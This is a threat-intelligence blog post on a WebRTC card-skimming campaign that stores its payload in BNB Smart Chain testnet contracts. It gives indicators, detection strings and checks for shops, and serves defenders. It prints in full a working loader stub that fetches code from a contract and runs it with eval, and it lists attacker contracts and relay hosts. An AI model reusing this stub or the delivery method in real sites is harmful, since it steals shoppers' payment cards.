---
title: "Skimmers on the blockchain: a WebRTC card skimmer delivered from BNB Smart Chain contracts"
slug: "etherhiding-webrtc-skimmer"
date: 2026-12-15
draft: false
description: "The operator behind the BrandStatic / TURNcoat WebRTC skimmer also delivers it from smart contracts on BNB Smart Chain's test network, with IPFS as an earlier host. The shop's page names no attacker domain, the payload can't be taken down, and swapping it costs nothing. How it works, indicators, and what to check."
categories: ["threat-intel"]
tags: ["e-skimming", "magecart", "webrtc", "etherhiding", "blockchain", "ipfs", "threat-intel", "indicators"]
author: "PCI Oasis research"
canonicalURL: "https://www.pcioasis.com/blog/posts/threat-intel/etherhiding-webrtc-skimmer/"
ShowToc: true
TocOpen: true
cover:
  image: "images/social/etherhiding.png"
  alt: "WebRTC card skimmer delivered from BNB Smart Chain contracts: PCI Oasis threat intel"
  hidden: true
---

## Summary

While tracing the [BrandStatic / TURNcoat WebRTC skimmer](/blog/posts/threat-intel/brandstatic-webrtc-skimmer-campaign/), we found a second way its operator gets code onto shops: **the skimmer is stored in smart contracts on BNB Smart Chain's test network and read into the page at run time.** This technique, called **EtherHiding**, was first described by Guardio Labs in 2023 for the ClearFake fake-browser-update campaign. Confiant has since reported [Magecart skimmers using it](https://blog.confiant.com/p/skimming-on-the-blockchain-a-magecart).

What's new here is what comes out of the contracts: not a fake update page, but the same **relay-only WebRTC card skimmer**, using the same relay servers we track in BrandStatic. Earlier captures show the operator also hosted payloads on **IPFS**.

- **No attacker domain on the shop's page.** The injected code only asks a public blockchain node to read a value. Domain blocklists, script inventories that key on third-party hosts, and URL-based scanners have nothing to match.
- **The payload can't be taken down.** A contract can't be deleted, and the public nodes that serve it are legitimate infrastructure.
- **It's free and instant to change.** Test-network coins cost nothing. One transaction replaces the payload for every shop that reads that contract.
- **Reading leaves no trace.** A read doesn't create a transaction, so the blockchain doesn't record who loaded the skimmer.

We have found it on shops in the US and Australia, on WordPress/WooCommerce, PrestaShop and Magento 1. At our 15 December check, 11 of them were still serving it, and we notified each of them that day.

## How it works

### 1. A small stub on the shop

The stub is between 300 and 2,500 bytes. On some shops it sits in the home page HTML. On others it's appended to one of the shop's own JavaScript files: a copy of jQuery Migrate, a slider plugin's helper library, a theme bundle or a countdown widget. The shortest version we found, in full:

```js
fetch("https://bsc-testnet-rpc.publicnode.com",{method:"POST",
  headers:{"Content-Type":"application/json"},
  body:'{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{"to":"0x6EA51cB4db1A0271fCB6781658d7b8c6972A938c","data":"0xe2179b8e"},"latest"]}'})
.then(r=>r.json()).then(j=>{let h=j.result,l=parseInt(h.slice(66,130),16)*2;
  eval(h.slice(130,130+l).replace(/../g,c=>String.fromCharCode(parseInt(c,16))))})
```

It sends a JSON-RPC `eth_call` (a read-only call) to a public BNB Smart Chain **testnet** node. It calls function `0xe2179b8e` on one contract, decodes the returned string and runs it.

### 2. The contract is just a storage box

Every contract we found has the same code: 1,167 bytes with SHA-256 `54c596cc…5ac29`. It has two functions:

- **`0xe2179b8e`:** returns a stored string. Anyone can call it.
- **`0x8ca3c553`:** replaces the string. Only the wallet that owns the contract can call it.

So the contract is a remote file that only the attacker can write and anyone can read.

#### Isn't a blockchain immutable?

Its history is, but a contract's current value doesn't have to be. Think of a noticeboard with a permanent logbook: old entries stay in the logbook, but the board's owner can still pin up a new notice.

- **What's fixed:** the contract's address, its code and the record of past transactions.
- **What can change:** the string the contract stores. The code includes a function to replace it, so the owner sends one transaction and the string is different from then on.

The stub asks for the `"latest"` value on each page load. The address in the shop's page stays the same, but the code it returns can change at any time.

### 3. Two hops, then the skimmer

The first contract usually returns another small loader, which reads a second contract that holds the real payload. Payloads may be compressed (`GZIP:` + base64) or encrypted (`ENC:`). The encrypted ones use AES-CBC, keyed with the SHA-256 of a per-site string passed into the stub, such as `}("A4rs…")`. The code then runs through `new Function()`.

The two hops let the operator repoint a whole group of shops by rewriting one contract. Five shops we found all read the same first contract.

### 4. Fallbacks

The larger stub tries seven public testnet nodes: `bsc-testnet-rpc.publicnode.com` and six `data-seed-prebsc-*.bnbchain.org` nodes. One version first tries four look-alike endpoints that the operator runs:

- `cloudflare.apiproxying.com`
- `cloudflare.apiconteiner.com`
- `cloudflare.apitelemost.com`
- `cloudflare.apisynchro.com`

### 5. What comes out

| Chain | Final payload |
|---|---|
| 1 shop (Magento 1) | WebSocket loader for `wss://backupper.pro/stats`. It checks for phones and open developer tools before connecting. |
| 2 shops | Relay-only WebRTC skimmer via TURN server `relay.backupper.pro:443` |
| 6 shops: 5 through one shared contract, 1 through its own encrypted contract | WebRTC skimmer with no relay at all: a forged connection straight to `103.141.13.26` on UDP port 3479 |
| 1 shop | Obfuscated WebRTC skimmer via `api.cloudservicecon.com`, a domain its registrar has since suspended |
| 2 shops, one shared encrypted contract | Obfuscated WebRTC skimmer |

All of these are the relay-only family described in our [BrandStatic update](/blog/posts/threat-intel/brandstatic-webrtc-skimmer-campaign/). The loader builds the WebRTC connection's details itself instead of asking a server for them. It opens a data channel, receives the card-stealing code through it and runs it.

### Where IPFS fits

In public scans from 17 and 20 November, one of these shops also loaded a file from **IPFS** (content ID `bafkreib72bdbl5…`) through the Pinata and nft.storage gateways. By 11 December its stub read only from the blockchain. IPFS works on the same principle: content is addressed by its hash and served by many independent gateways, so it can't be removed from one place. It looks like an earlier, or alternate, payload host for the same chain.

## Why it's hard to stop

- **Nothing to block by name.** The page contains a blockchain node's address and a contract address, not an attacker domain.
- **The relay servers sit behind the contract.** Defenders who block a relay domain see it replaced at the next contract update. Shops don't need to change anything.
- **The skimming code still never exists as a file.** As in the rest of BrandStatic, it arrives over the WebRTC data channel and runs in memory.

There is one weak point: the read itself is an ordinary HTTPS request from the shopper's browser to a blockchain node. A shop has no reason to talk to a BNB Smart Chain testnet node, least of all from a payment page.

The permanent record also helps defenders:

- **Updates can be watched.** Anyone can read these contracts, so checking them regularly shows when the operator publishes a new version. If that version names a new relay server, it can be blocked early.
- **Updates leave evidence.** Reading a contract leaves no trace, but changing one does: the transaction records the new string and the wallet that sent it. Looking through past transactions usually takes a block explorer or an archive node, because ordinary public nodes keep only recent state.

## Indicators

```
Getter selector   0xe2179b8e  (eth_call data)      setter 0x8ca3c553
Contract code     SHA-256 54c596cc5eca6b1c473a8ef607489aaef7a132489229b08e4404e08a3df5ac29
Chain             BNB Smart Chain testnet (chain ID 97)
Contracts         0x6EA51cB4db1A0271fCB6781658d7b8c6972A938c   0x72507CD2eC62f89D97cbf639E807A63783e5EED6
                  0x34e71278b8D0a778e392544A5314dE6Fd276D772   0x3e2991b9D63fa34BC49465FF97c364C5B2cfaAF7
                  0x754D21Cff5cF4ddc506159E95b06084024e0b33E   0xAeF2ed8B69eFb5C1B9e75990A5F90D02Eb5f84F8
                  0xeED9e134CE64BF74bE001A942Ee3e3Cb5C12c999   0x3d4aa83fE2AcEb83A40aE09F03aDdd560aBb5a85
                  0xB72158BB6642C92eF042AaA681E1Ffb8B738ef65   0xbb0F1C129d6408e60846AEA208D27122f4876dA7
                  0x86b1Ee2bC1Af4e454C3E4541a85341e10741906d
Operator RPC      cloudflare.apiproxying.com  cloudflare.apiconteiner.com
                  cloudflare.apitelemost.com  cloudflare.apisynchro.com
Public RPC used   bsc-testnet-rpc.publicnode.com, data-seed-prebsc-{1,2}-s{1,2,3}.bnbchain.org:8545
                  (legitimate infrastructure; suspicious only when called from a shop's page)
Relays            relay.backupper.pro:443 (TURN), wss://backupper.pro/stats, 103.141.13.26 UDP 3479,
                  api.cloudservicecon.com:443 (TURN)
IPFS              bafkreib72bdbl5… via Pinata / nft.storage gateways
Strings           "data":"0xe2179b8e"   data-seed-prebsc   bsc-testnet-rpc   "ENC:"   "GZIP:"
                  'RTC'+'Peer'+'Connec'+'tion'   iceTransportPolicy:'relay'   'gz:'+location.href
```

## What to check

1. **Search your served JavaScript and HTML for `eth_call`, `0xe2179b8e`, `data-seed-prebsc` and `bsc-testnet-rpc`.** Search the files as your server actually delivers them, not just your repository. These stubs were appended to copies of common libraries.
2. **Compare served files against what you deployed.** Here the injected code sits in the shop's own files, so a file-integrity check of the deployed site catches it.
3. **Restrict `connect-src` on payment pages.** A shop has no reason to reach blockchain nodes or IPFS gateways. An allowlist blocks the stub's read, so the skimmer never arrives. It doesn't block a skimmer that's already been written into the page, so do this together with 1 and 2.
4. **Watch for WebRTC on payment pages.** A `RTCPeerConnection` with `iceTransportPolicy: 'relay'`, or one whose answer is set without any signalling request, shouldn't happen on a checkout page.
5. **Rotate admin and hosting credentials, and update plugins and themes.** In every case the stub was written into the shop's own files, so the attacker had write access to the site.

## Credit

EtherHiding was named by Guardio Labs in 2023. Confiant documented its use by Magecart skimmers. The connection to the BrandStatic / TURNcoat relay infrastructure, the contracts and the payloads described here are from our own analysis, based on public scans and read-only queries to the blockchain. We didn't run any of the payloads.
